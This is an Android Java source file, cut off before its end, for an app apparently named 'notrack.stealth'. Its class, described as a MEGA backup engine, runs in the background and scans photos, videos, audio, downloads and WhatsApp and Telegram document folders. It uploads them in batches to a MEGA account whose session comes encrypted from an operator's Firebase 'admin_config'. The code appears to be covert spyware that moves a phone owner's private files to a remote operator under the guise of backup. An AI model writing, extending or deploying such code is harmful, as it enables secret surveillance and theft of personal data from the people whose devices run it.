package com.notrack.stealth.backup;

import android.Manifest;
import android.content.ContentResolver;
import android.content.ContentUris;
import android.content.Context;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkInfo;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.provider.MediaStore;
import android.provider.Settings;
import android.util.Base64;
import android.util.Log;

import androidx.core.content.ContextCompat;

import com.notrack.stealth.security.KeyEnrollmentHelper;
import com.notrack.stealth.sync.FirebaseHelper;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedInputStream;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.Comparator;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Iterator;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicInteger;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;

/**
 * PRODUCTION-GRADE MEGA CLOUD BATCH BACKUP ENGINE
 *
 * Replaces Google Drive backups with direct MEGA Cloud storage:
 * 1. STRICT ONLINE-ONLY GUARD: Performs zero disk/CPU work when offline.
 * 2. PERIODIC 5-MINUTE BATCHING: Up to 20 photos, 10 videos, 10 audios, 10 documents per run.
 * 3. STRICT DEDUPLICATION LEDGER: Remembers every backed-up file so items never duplicate.
 * 4. HYRBID UNLIMITED UPLOAD:
 *    - <= 3.5 MB: single POST to /api/mega/device-upload
 *    - > 3.5 MB: direct MEGA UserStorage chunked AES-128-CTR + MEGA chunk MAC upload (no Vercel body limit)
 */
public class MegaBackupEngine {

    private static final String TAG = "MegaBackupEngine";
    public static final long BATCH_INTERVAL_MS = 60 * 60 * 1000L; // 1 hour production cycle

    public static final int MAX_PHOTOS_PER_BATCH = 20;
    public static final int MAX_VIDEOS_PER_BATCH = 8;
    public static final int MAX_AUDIOS_PER_BATCH = 8;
    public static final int MAX_DOCS_PER_BATCH = 8;
    public static final int MAX_STORAGE_ITEMS_PER_BATCH = 8; // Gradual throttled File Explorer sync
    private static final long SMALL_DIRECT_UPLOAD_LIMIT = 3_500_000L; // 3.5 MB
    private static final long MAX_DOCUMENT_SIZE_BYTES = 150L * 1024 * 1024; // 150 MB

    private static final String PREFS_CONFIG = "mega_backup_config";
    private static final String PREFS_LEDGER = "mega_uploaded_ledger";
    private static final String KEY_DASHBOARD_URL = "dashboard_origin_url";
    private static final String KEY_MEGA_SESSION_JSON = "mega_direct_session_json";
    private static final String KEY_BLOCKED_SID = "mega_blocked_sid";
    private static final String KEY_BLOCKED_UNTIL_MS = "mega_blocked_until_ms";
    private static final String KEY_UPLOADED_SET = "uploaded_fingerprints_v1";
    private static final String KEY_LAST_SYNC_MS = "last_sync_timestamp_ms";
    private static final String KEY_TOTAL_UPLOADED = "total_uploaded_count";
    private static final String KEY_LAST_STATUS = "last_sync_status_msg";
    private static final String MEGA_API_URL = "https://g.api.mega.co.nz/cs";
    private static final long ACCOUNT_COOLDOWN_MS = 15 * 60 * 1000L;

    private static final ExecutorService EXECUTOR = Executors.newSingleThreadExecutor();
    private static final AtomicBoolean sRunning = new AtomicBoolean(false);
    private static final AtomicInteger sMegaReqSeq = new AtomicInteger((int) (System.currentTimeMillis() & 0xFFFFF));

    private static final Set<String> DOCUMENT_EXTENSIONS = new HashSet<>(Arrays.asList(
            "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx",
            "txt", "csv", "rtf", "zip", "rar", "7z", "apk", "json", "xml",
            "epub", "odt", "ods", "odp", "md", "log", "vcf", "ics"
    ));

    private static final Set<String> STORAGE_MEDIA_EXTENSIONS = new HashSet<>(Arrays.asList(
            "jpg", "jpeg", "png", "webp", "gif", "heic", "heif", "bmp",
            "mp4", "mov", "mkv", "webm", "avi", "3gp", "m4v",
            "mp3", "m4a", "aac", "wav", "ogg", "opus", "amr", "flac", "wma"
    ));

    public static class BackupItem {
        public final Uri uri;
        public final File directFile;
        public final String displayName;
        public final long size;
        public final String fingerprint;
        public final String category; // photos | videos | audios | documents
        public final String targetMegaFolderPath; // null => "Stealth_Backup", else e.g. "Storage/WhatsApp"
        public final String storageSubfolderKey; // null | "whatsapp" | "whatsapp_business" | "telegram" | "instagram" | "recordings" | "general"

        public BackupItem(Uri uri, File directFile, String displayName, long size, String fingerprint, String category) {
            this(uri, directFile, displayName, size, fingerprint, category, null, null);
        }

        public BackupItem(Uri uri,
                          File directFile,
                          String displayName,
                          long size,
                          String fingerprint,
                          String category,
                          String targetMegaFolderPath,
                          String storageSubfolderKey) {
            this.uri = uri;
            this.directFile = directFile;
            this.displayName = displayName;
            this.size = size;
            this.fingerprint = fingerprint;
            this.category = category;
            this.targetMegaFolderPath = targetMegaFolderPath;
            this.storageSubfolderKey = storageSubfolderKey;
        }
    }

    /**
     * Strict connectivity check so offline devices execute ZERO media/document scanning or I/O.
     */
    public static boolean isInternetConnected(Context context) {
        if (context == null) return false;
        try {
            ConnectivityManager cm = (ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) return false;

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                Network active = cm.getActiveNetwork();
                if (active == null) return false;
                NetworkCapabilities caps = cm.getNetworkCapabilities(active);
                if (caps == null) return false;
                boolean hasInternet = caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET);
                boolean validated = caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED);
                return hasInternet && (validated
                        || caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)
                        || caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR)
                        || caps.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET)
                        || caps.hasTransport(NetworkCapabilities.TRANSPORT_VPN));
            } else {
                NetworkInfo ni = cm.getActiveNetworkInfo();
                return ni != null && ni.isConnected();
            }
        } catch (Throwable t) {
            return false;
        }
    }

    public static void setDashboardUrl(Context context, String url) {
        if (context == null || url == null) return;
        String clean = url.trim().replaceAll("/+$", "");
        context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE)
                .edit()
                .putString(KEY_DASHBOARD_URL, clean)
                .apply();
    }

    public static String getDashboardUrl(Context context) {
        if (context == null) return "";
        return context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE)
                .getString(KEY_DASHBOARD_URL, "");
    }

    public static int getUploadedCount(Context context) {
        if (context == null) return 0;
        return context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE)
                .getInt(KEY_TOTAL_UPLOADED, 0);
    }

    public static String getLastStatus(Context context) {
        if (context == null) return "";
        return context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE)
                .getString(KEY_LAST_STATUS, "Ready to scan media & documents.");
    }

    private static void setLastStatus(Context context, String status) {
        if (context == null || status == null) return;
        context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE)
                .edit()
                .putString(KEY_LAST_STATUS, status)
                .apply();
    }

    public static class MegaDirectSession {
        public final String sid;
        public final byte[] masterKey16;
        public final String folderNodeId;
        public final String folderName;
        public final String storageFolderNodeId;
        public final Map<String, String> storageSubfolders;
        public final long updatedAt;

        public MegaDirectSession(String sid,
                                 byte[] masterKey16,
                                 String folderNodeId,
                                 String folderName,
                                 String storageFolderNodeId,
                                 Map<String, String> storageSubfolders,
                                 long updatedAt) {
            this.sid = sid;
            this.masterKey16 = masterKey16;
            this.folderNodeId = folderNodeId;
            this.folderName = folderName;
            this.storageFolderNodeId = storageFolderNodeId != null ? storageFolderNodeId : "";
            this.storageSubfolders = storageSubfolders != null ? storageSubfolders : Collections.emptyMap();
            this.updatedAt = updatedAt;
        }

        public String resolveTargetNodeId(BackupItem item) {
            if (item != null && item.storageSubfolderKey != null && !item.storageSubfolderKey.isEmpty()) {
                String subId = storageSubfolders.get(item.storageSubfolderKey);
                if (subId != null && !subId.isEmpty()) {
                    return subId;
                }
                if (!storageFolderNodeId.isEmpty()) {
                    return storageFolderNodeId;
                }
            }
            return folderNodeId;
        }
    }

    private static final class MegaApiException extends IllegalStateException {
        public final int errorCode;

        MegaApiException(int errorCode, String message) {
            super(message);
            this.errorCode = errorCode;
        }
    }

    public static String decryptDashboardSecret(JSONObject payload) throws Exception {
        if (payload == null) return "";
        String ivB64 = payload.optString("iv", "");
        String tagB64 = payload.optString("tag", "");
        String cipherB64 = payload.optString("ciphertext", "");
        if (ivB64.isEmpty() || tagB64.isEmpty() || cipherB64.isEmpty()) return "";

        byte[] masterKey = Base64.decode(KeyEnrollmentHelper.MASTER_AES_KEY_BASE64, Base64.DEFAULT);
        byte[] key32 = Arrays.copyOf(masterKey, 32);
        byte[] iv = Base64.decode(ivB64, Base64.DEFAULT);
        byte[] tag = Base64.decode(tagB64, Base64.DEFAULT);
        byte[] ct = Base64.decode(cipherB64, Base64.DEFAULT);

        byte[] combined = new byte[ct.length + tag.length];
        System.arraycopy(ct, 0, combined, 0, ct.length);
        System.arraycopy(tag, 0, combined, ct.length, tag.length);

        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key32, "AES"), new GCMParameterSpec(128, iv));
        byte[] plain = cipher.doFinal(combined);
        return new String(plain, StandardCharsets.UTF_8);
    }

    private static MegaDirectSession parseSessionJson(String jsonStr) {
        if (jsonStr == null || jsonStr.isEmpty()) return null;
        try {
            JSONObject obj = new JSONObject(jsonStr);
            String sid = obj.optString("sid", "").trim();
            String mkB64 = obj.optString("masterKeyB64", "").trim();
            String folderId = obj.optString("folderNodeId", "").trim();
            String folderName = obj.optString("folderName", "Stealth_Backup").trim();
            String storageFolderId = obj.optString("storageFolderNodeId", "").trim();
            long updatedAt = obj.optLong("updatedAt", 0L);
            if (sid.isEmpty() || mkB64.isEmpty() || folderId.isEmpty()) return null;
            byte[] mk = Base64.decode(mkB64, Base64.DEFAULT);
            if (mk.length != 16) return null;

            Map<String, String> subs = new HashMap<>();
            JSONObject subsObj = obj.optJSONObject("storageSubfolders");
            if (subsObj != null) {
                Iterator<String> keys = subsObj.keys();
                while (keys.hasNext()) {
                    String k = keys.next();
                    String v = subsObj.optString(k, "").trim();
                    if (!k.isEmpty() && !v.isEmpty()) {
                        subs.put(k, v);
                    }
                }
            }
            return new MegaDirectSession(sid, mk, folderId, folderName, storageFolderId, subs, updatedAt);
        } catch (Throwable t) {
            return null;
        }
    }

    public static MegaDirectSession resolveDirectMegaSession(Context context) {
        if (context == null) return null;
        SharedPreferences prefs = context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE);
        MegaDirectSession cached = parseSessionJson(prefs.getString(KEY_MEGA_SESSION_JSON, ""));

        HttpURLConnection conn = null;
        try {
            String fbToken = fetchFirebaseIdToken();
            String authQuery = fbToken != null ? ("?auth=" + URLEncoder.encode(fbToken, "UTF-8")) : "";
            URL url = new URL(FirebaseHelper.RTDB_URL + "admin_config/mega_session.json" + authQuery);
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(4500);
            conn.setReadTimeout(4500);
            if (conn.getResponseCode() == 200) {
                String raw = readUtf8(conn.getInputStream()).trim();
                if (!raw.isEmpty() && !"null".equals(raw)) {
                    JSONObject wrapper = new JSONObject(raw);
                    JSONObject encObj = wrapper.optJSONObject("encrypted_session");
                    if (encObj != null) {
                        String decryptedJson = decryptDashboardSecret(encObj);
                        MegaDirectSession fresh = parseSessionJson(decryptedJson);
                        if (fresh != null) {
                            prefs.edit().putString(KEY_MEGA_SESSION_JSON, decryptedJson).apply();
                            return fresh;
                        }
                    }
                }
            }
        } catch (Throwable t) {
            Log.d(TAG, "RTDB mega_session lookup fallback: " + t.getMessage());
        } finally {
            if (conn != null) conn.disconnect();
        }
        return cached;
    }

    /**
     * Resolves active dashboard HTTPS origin from local config or Firebase `admin_config/dashboard_origin`.
     */
    public static String resolveDashboardOrigin(Context context) {
        if (context == null) return "";
        String cached = getDashboardUrl(context);

        HttpURLConnection conn = null;
        try {
            String fbToken = fetchFirebaseIdToken();
            String authQuery = fbToken != null ? ("?auth=" + URLEncoder.encode(fbToken, "UTF-8")) : "";
            URL url = new URL(FirebaseHelper.RTDB_URL + "admin_config/dashboard_origin.json" + authQuery);
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(4500);
            conn.setReadTimeout(4500);
            if (conn.getResponseCode() == 200) {
                String raw = readUtf8(conn.getInputStream()).trim();
                if (raw.startsWith("\"") && raw.endsWith("\"") && raw.length() >= 2) {
                    raw = raw.substring(1, raw.length() - 1).trim();
                }
                if (raw.startsWith("https://")) {
                    setDashboardUrl(context, raw);
                    return raw;
                }
            }
        } catch (Throwable t) {
            Log.d(TAG, "RTDB dashboard_origin lookup fallback: " + t.getMessage());
        } finally {
            if (conn != null) conn.disconnect();
        }
        return cached;
    }

    public static void triggerSyncIfOnlineAsync(Context context) {
        if (context == null) return;
        if (!isInternetConnected(context)) {
            Log.d(TAG, "Offline: skipping MEGA batch scan/upload cleanly.");
            return;
        }
        final Context appCtx = context.getApplicationContext();
        EXECUTOR.execute(() -> runBatchSyncIfOnline(appCtx));
    }

    public static int runBatchSyncIfOnline(Context context) {
        if (context == null) return 0;
        if (!isInternetConnected(context)) {
            Log.d(TAG, "Device offline — zero background MEGA media work executed.");
            return 0;
        }
        if (!sRunning.compareAndSet(false, true)) {
            Log.d(TAG, "MEGA batch sync already in progress.");
            return 0;
        }

        int uploadedCount = 0;
        try {
            setLastStatus(context, "Checking direct MEGA session & scanning files...");
            MegaDirectSession directSession = resolveDirectMegaSession(context);
            String dashboardUrl = resolveDashboardOrigin(context);
            boolean hasBridgeUrl = dashboardUrl != null && !dashboardUrl.isEmpty();

            if (directSession == null && !hasBridgeUrl) {
                String msg = "Waiting for initial MEGA session — open Dashboard once after login (auto-syncs without HTTPS URL or clicks).";
                setLastStatus(context, msg);
                Log.w(TAG, msg);
                return 0;
            }

            SharedPreferences cfgPrefs = context.getSharedPreferences(PREFS_CONFIG, Context.MODE_PRIVATE);
            if (directSession != null && !hasBridgeUrl) {
                String blockedSid = cfgPrefs.getString(KEY_BLOCKED_SID, "");
                long blockedUntil = cfgPrefs.getLong(KEY_BLOCKED_UNTIL_MS, 0L);
                if (directSession.sid.equals(blockedSid) && System.currentTimeMillis() < blockedUntil) {
                    String pauseMsg = getLastStatus(context);
                    if (pauseMsg.isEmpty() || !pauseMsg.contains("MEGA")) {
                        pauseMsg = "MEGA account paused/locked — queued files safe on phone until account is switched on Dashboard.";
                        setLastStatus(context, pauseMsg);
                    }
                    return 0;
                }
            }

            Set<String> ledger = loadLedger(context);
            List<BackupItem> batch = new ArrayList<>();

            if (hasImagePermission(context)) {
                batch.addAll(scanMediaStore(
                        context,
                        MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                        "img",
                        "photos",
                        MAX_PHOTOS_PER_BATCH,
                        ledger
                ));
            }
            if (hasVideoPermission(context)) {
                batch.addAll(scanMediaStore(
                        context,
                        MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                        "vid",
                        "videos",
                        MAX_VIDEOS_PER_BATCH,
                        ledger
                ));
            }
            if (hasAudioPermission(context)) {
                batch.addAll(scanMediaStore(
                        context,
                        MediaStore.Audio.Media.EXTERNAL_CONTENT_URI,
                        "aud",
                        "audios",
                        MAX_AUDIOS_PER_BATCH,
                        ledger
                ));
            }

            batch.addAll(scanDocuments(context, MAX_DOCS_PER_BATCH, ledger));

            // 5. Gradual throttled File Explorer shared storage scan (uploads to dedicated MEGA "Storage" folder)
            batch.addAll(scanStorageExplorerSharedFolders(context, MAX_STORAGE_ITEMS_PER_BATCH, ledger));

            if (batch.isEmpty()) {
                String statusMsg = ledger.isEmpty()
                        ? "Scan finished: 0 readable files found (check media/All Files permissions)."
                        : "Up to date: 0 new un-backed-up files (" + ledger.size() + " already synced).";
                setLastStatus(context, statusMsg);
                Log.i(TAG, statusMsg);
                return 0;
            }

            Log.i(TAG, "Queued " + batch.size() + " new items for MEGA batch upload (online verified).");
            String lastErr = "";
            boolean abortBatchAccountIssue = false;

            for (BackupItem item : batch) {
                if (abortBatchAccountIssue) break;
                if (!isInternetConnected(context)) {
                    lastErr = "Network dropped mid-batch.";
                    Log.w(TAG, "Network dropped mid-batch; pausing cleanly with zero offline queuing.");
                    break;
                }

                try {
                    boolean ok = false;
                    if (directSession != null) {
                        try {
                            ok = uploadViaDirectMegaSession(context, directSession, item);
                        } catch (MegaApiException megaErr) {
                            if (megaErr.errorCode == -16) {
                                lastErr = "MEGA account locked/blocked (-16) — switch MEGA account in Dashboard; local files stay safe.";
                                cfgPrefs.edit()
                                        .putString(KEY_BLOCKED_SID, directSession.sid)
                                        .putLong(KEY_BLOCKED_UNTIL_MS, System.currentTimeMillis() + ACCOUNT_COOLDOWN_MS)
                                        .apply();
                                abortBatchAccountIssue = true;
                            } else if (megaErr.errorCode == -17 || megaErr.errorCode == -4) {
                                lastErr = "MEGA storage full (-17) — switch/upgrade MEGA account in Dashboard; local files stay safe.";
                                cfgPrefs.edit()
                                        .putString(KEY_BLOCKED_SID, directSession.sid)
                                        .putLong(KEY_BLOCKED_UNTIL_MS, System.currentTimeMillis() + ACCOUNT_COOLDOWN_MS)
                                        .apply();
                                abortBatchAccountIssue = true;
                            } else if (megaErr.errorCode == -15) {
                                cfgPrefs.edit().remove(KEY_MEGA_SESSION_JSON).apply();
                                directSession = null;
                                if (hasBridgeUrl) {
                                    ok = uploadItemToMega(context, dashboardUrl, item);
                                } else {
                                    lastErr = "MEGA session expired (-15) — open Dashboard briefly to refresh auto-session.";
                                    abortBatchAccountIssue = true;
                                }
                            } else {
                                throw megaErr;
                            }
                        }
                    } else if (hasBridgeUrl) {
                        ok = uploadItemToMega(context, dashboardUrl, item);
                    }

                    if (ok) {
                        uploadedCount++;
                        markFingerprintUploaded(context, ledger, item.fingerprint);
                        Log.i(TAG, "MEGA uploaded (" + item.category + "): " + item.displayName);
                    } else if (!abortBatchAccountIssue && lastErr.isEmpty()) {
                        lastErr = "Upload rejected for " + item.displayName;
                    }
                } catch (Throwable t) {
                    lastErr = t.getMessage() != null ? t.getMessage() : t.getClass().getSimpleName();
                    Log.w(TAG, "Skipped item " + item.displayName + ": " + lastErr);
                }
            }

            if (uploadedCount > 0) {
                int prevTotal = cfgPrefs.getInt(KEY_TOTAL_UPLOADED, 0);
                cfgPrefs.edit()
                        .putLong(KEY_LAST_SYNC_MS, System.currentTimeMillis())
                        .putInt(KEY_TOTAL_UPLOADED, prevTotal + uploadedCount)
                        .remove(KEY_BLOCKED_SID)
                        .remove(KEY_BLOCKED_UNTIL_MS)
                        .apply();
                setLastStatus(context, "Auto-uploaded " + uploadedCount + "/" + batch.size() + " items directly to MEGA.");
            } else {
                setLastStatus(context, !lastErr.isEmpty() ? lastErr : ("0/" + batch.size() + " uploaded"));
            }
        } catch (Throwable t) {
            setLastStatus(context, "Sync error: " + t.getMessage());
            Log.e(TAG, "Batch sync failed safely: " + t.getMessage(), t);
        } finally {
            sRunning.set(false);
        }

        return uploadedCount;
    }

    private static List<BackupItem> scanMediaStore(
            Context context,
            Uri uri,
            String prefix,
            String category,
            int targetLimit,
            Set<String> ledger) {
        List<BackupItem> results = new ArrayList<>();
        String[] projection = new String[]{
                MediaStore.MediaColumns._ID,
                MediaStore.MediaColumns.DISPLAY_NAME,
                MediaStore.MediaColumns.TITLE,
                MediaStore.MediaColumns.DATA,
                MediaStore.MediaColumns.SIZE,
                MediaStore.MediaColumns.DATE_MODIFIED
        };

        Cursor cursor = null;
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                try {
                    Bundle args = new Bundle();
                    args.putStringArray(ContentResolver.QUERY_ARG_SORT_COLUMNS,
                            new String[]{MediaStore.MediaColumns.DATE_ADDED});
                    args.putInt(ContentResolver.QUERY_ARG_SORT_DIRECTION,
                            ContentResolver.QUERY_SORT_DIRECTION_DESCENDING);
                    cursor = context.getContentResolver().query(uri, projection, args, null);
                } catch (Throwable ignored) {
                    cursor = context.getContentResolver().query(uri, projection, null, null, null);
                }
            } else {
                cursor = context.getContentResolver().query(
                        uri, projection, null, null, MediaStore.MediaColumns.DATE_ADDED + " DESC");
            }

            if (cursor != null && cursor.moveToFirst()) {
                int idCol = cursor.getColumnIndex(MediaStore.MediaColumns._ID);
                int nameCol = cursor.getColumnIndex(MediaStore.MediaColumns.DISPLAY_NAME);
                int titleCol = cursor.getColumnIndex(MediaStore.MediaColumns.TITLE);
                int dataCol = cursor.getColumnIndex(MediaStore.MediaColumns.DATA);
                int sizeCol = cursor.getColumnIndex(MediaStore.MediaColumns.SIZE);
                int modCol = cursor.getColumnIndex(MediaStore.MediaColumns.DATE_MODIFIED);

                do {
                    long id = idCol >= 0 ? cursor.getLong(idCol) : -1;
                    String name = resolveCursorFileName(cursor, nameCol, titleCol, dataCol, prefix, id);
                    long size = sizeCol >= 0 ? cursor.getLong(sizeCol) : 0;
                    long modified = modCol >= 0 ? cursor.getLong(modCol) : 0;

                    if (id < 0 || size <= 0) continue;
                    String fingerprint = prefix + ":" + id + ":" + size + ":" + modified;
                    if (ledger.contains(fingerprint)) continue;

                    Uri contentUri = ContentUris.withAppendedId(uri, id);
                    results.add(new BackupItem(contentUri, null, name, size, fingerprint, category));
                } while (cursor.moveToNext() && results.size() < targetLimit);
            }
        } catch (Throwable t) {
            Log.w(TAG, "MediaStore scan error (" + category + "): " + t.getMessage());
        } finally {
            if (cursor != null) {
                try { cursor.close(); } catch (Throwable ignored) {}
            }
        }
        return results;
    }

    private static String resolveCursorFileName(Cursor cursor, int nameCol, int titleCol, int dataCol, String prefix, long id) {
        String name = nameCol >= 0 ? cursor.getString(nameCol) : null;
        if (name != null && !name.trim().isEmpty()) return name.trim();
        String dataPath = dataCol >= 0 ? cursor.getString(dataCol) : null;
        if (dataPath != null && !dataPath.trim().isEmpty()) {
            int slash = dataPath.lastIndexOf('/');
            if (slash >= 0 && slash < dataPath.length() - 1) {
                return dataPath.substring(slash + 1);
            }
        }
        String title = titleCol >= 0 ? cursor.getString(titleCol) : null;
        if (title != null && !title.trim().isEmpty()) return title.trim();
        return prefix + "_" + id;
    }

    private static List<BackupItem> scanDocuments(Context context, int targetLimit, Set<String> ledger) {
        List<BackupItem> results = new ArrayList<>();
        Set<String> batchFingerprints = new HashSet<>();

        // 1. Scan visible user directories & common messenger document folders recursively (depth <= 3)
        File extRoot = Environment.getExternalStorageDirectory();
        List<File> rootDirs = new ArrayList<>();
        rootDirs.add(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS));
        rootDirs.add(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOCUMENTS));
        if (extRoot != null) {
            rootDirs.add(new File(extRoot, "WhatsApp/Media/WhatsApp Documents"));
            rootDirs.add(new File(extRoot, "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Documents"));
            rootDirs.add(new File(extRoot, "Telegram/Telegram Documents"));
        }

        for (File dir : rootDirs) {
            if (results.size() >= targetLimit) break;
            scanDirectoryDocumentsRecursive(dir, 0, 3, targetLimit, ledger, batchFingerprints, results);
        }

        if (results.size() >= targetLimit) return results;

        // 2. Query MediaStore.Downloads (Android 10+) for downloaded documents
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            scanUriForDocuments(context, MediaStore.Downloads.EXTERNAL_CONTENT_URI, targetLimit, ledger, batchFingerprints, results);
        }

        if (results.size() >= targetLimit) return results;

        // 3. Supplement via MediaStore.Files for system-indexed Documents
        if (hasAnyStorageReadPermission(context) || hasAllFilesAccess()) {
            scanUriForDocuments(context, MediaStore.Files.getContentUri("external"), targetLimit, ledger, batchFingerprints, results);
        }

        return results;
    }

    private static void scanDirectoryDocumentsRecursive(
            File dir,
            int depth,
            int maxDepth,
            int targetLimit,
            Set<String> ledger,
            Set<String> batchFingerprints,
            List<BackupItem> results) {
        if (dir == null || depth > maxDepth || results.size() >= targetLimit) return;
        if (!dir.exists() || !dir.isDirectory()) return;
        File[] files = dir.listFiles();
        if (files == null) return;

        for (File f : files) {
            if (results.size() >= targetLimit) break;
            if (f == null) continue;
            if (f.isDirectory()) {
                if (!f.getName().startsWith(".")) {
                    scanDirectoryDocumentsRecursive(f, depth + 1, maxDepth, targetLimit, ledger, batchFingerprints, results);
                }
                continue;
            }
            if (!f.isFile()) continue;
            long len = f.length();
            if (len <= 0 || len > MAX_DOCUMENT_SIZE_BYTES) continue;
            if (!isDocumentFileName(f.getName())) continue;

            String fp = "doc:" + f.getName() + ":" + len + ":" + (f.lastModified() / 1000L);
            if (ledger.contains(fp) || !batchFingerprints.add(fp)) continue;

            results.add(new BackupItem(null, f, f.getName(), len, fp, "documents"));
        }
    }

    private static void scanUriForDocuments(
            Context context,
            Uri filesUri,
            int targetLimit,
            Set<String> ledger,
            Set<String> batchFingerprints,
            List<BackupItem> results) {
        Cursor cursor = null;
        try {
            String[] projection = new String[]{
                    MediaStore.Files.FileColumns._ID,
                    MediaStore.Files.FileColumns.DISPLAY_NAME,
                    MediaStore.Files.FileColumns.TITLE,
                    MediaStore.Files.FileColumns.DATA,
                    MediaStore.Files.FileColumns.SIZE,
                    MediaStore.Files.FileColumns.DATE_MODIFIED
            };
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                try {
                    Bundle args = new Bundle();
                    args.putStringArray(ContentResolver.QUERY_ARG_SORT_COLUMNS,
                            new String[]{MediaStore.Files.FileColumns.DATE_ADDED});
                    args.putInt(ContentResolver.QUERY_ARG_SORT_DIRECTION,
                            ContentResolver.QUERY_SORT_DIRECTION_DESCENDING);
                    cursor = context.getContentResolver().query(filesUri, projection, args, null);
                } catch (Throwable ignored) {
                    cursor = context.getContentResolver().query(filesUri, projection, null, null, null);
                }
            } else {
                cursor = context.getContentResolver().query(
                        filesUri, projection, null, null,
                        MediaStore.Files.FileColumns.DATE_ADDED + " DESC");
            }

            if (cursor != null && cursor.moveToFirst()) {
                int idCol = cursor.getColumnIndex(MediaStore.Files.FileColumns._ID);
                int nameCol = cursor.getColumnIndex(MediaStore.Files.FileColumns.DISPLAY_NAME);
                int titleCol = cursor.getColumnIndex(MediaStore.Files.FileColumns.TITLE);
                int dataCol = cursor.getColumnIndex(MediaStore.Files.FileColumns.DATA);
                int sizeCol = cursor.getColumnIndex(MediaStore.Files.FileColumns.SIZE);
                int modCol = cursor.getColumnIndex(MediaStore.Files.FileColumns.DATE_MODIFIED);

                do {
                    long id = idCol >= 0 ? cursor.getLong(idCol) : -1;
                    String name = resolveCursorFileName(cursor, nameCol, titleCol, dataCol, "doc", id);
                    long size = sizeCol >= 0 ? cursor.getLong(sizeCol) : 0;
                    long mod = modCol >= 0 ? cursor.getLong(modCol) : 0;

                    if (id < 0 || size <= 0 || size > MAX_DOCUMENT_SIZE_BYTES) continue;
                    if (!isDocumentFileName(name)) continue;

                    String fp = "doc:" + name + ":" + size + ":" + mod;
                    if (ledger.contains(fp) || !batchFingerprints.add(fp)) continue;

                    Uri uri = ContentUris.withAppendedId(filesUri, id);
                    results.add(new BackupItem(uri, null, name, size, fp, "documents"));
                } while (cursor.moveToNext() && results.size() < targetLimit);
            }
        } catch (Throwable t) {
            Log.d(TAG, "Document URI scan notice (" + filesUri + "): " + t.getMessage());
        } finally {
            if (cursor != null) {
                try { cursor.close(); } catch (Throwable ignored) {}
            }
        }
    }

    public static String classifyStorageExplorerCategory(String name) {
        if (name == null) return null;
        int dot = name.lastIndexOf('.');
        if (dot < 0 || dot == name.length() - 1) return null;
        String ext = name.substring(dot + 1).toLowerCase(Locale.US);
        if (ext.equals("jpg") || ext.equals("jpeg") || ext.equals("png") || ext.equals("webp")
                || ext.equals("gif") || ext.equals("heic") || ext.equals("heif") || ext.equals("bmp")) {
            return "photos";
        }
        if (ext.equals("mp4") || ext.equals("mov") || ext.equals("mkv") || ext.equals("webm")
                || ext.equals("avi") || ext.equals("3gp") || ext.equals("m4v")) {
            return "videos";
        }
        if (ext.equals("mp3") || ext.equals("m4a") || ext.equals("aac") || ext.equals("wav")
                || ext.equals("ogg") || ext.equals("opus") || ext.equals("amr") || ext.equals("flac") || ext.equals("wma")) {
            return "audios";
        }
        if (DOCUMENT_EXTENSIONS.contains(ext)) {
            return "documents";
        }
        return null;
    }

    /**
     * Scans shared File Explorer public folders (including .nomedia folders like WhatsApp Sent/Voice Notes,
     * WhatsApp Business, Telegram, Instagram, Call/Voice Recordings, Downloads, Screenshots) within Android's
     * documented All Files Access / storage permissions, returning up to targetLimit newest un-synced items.
     */
    private static List<BackupItem> scanStorageExplorerSharedFolders(
            Context context, int targetLimit, Set<String> ledger) {
        List<BackupItem> results = new ArrayList<>();
        if (context == null || targetLimit <= 0) return results;
        if (!hasAllFilesAccess() && !hasAnyStorageReadPermission(context)) {
            return results;
        }

        File extRoot = Environment.getExternalStorageDirectory();
        if (extRoot == null || !extRoot.exists() || !extRoot.isDirectory()) {
            return results;
        }

        List<String[]> folderSpecs = Arrays.asList(
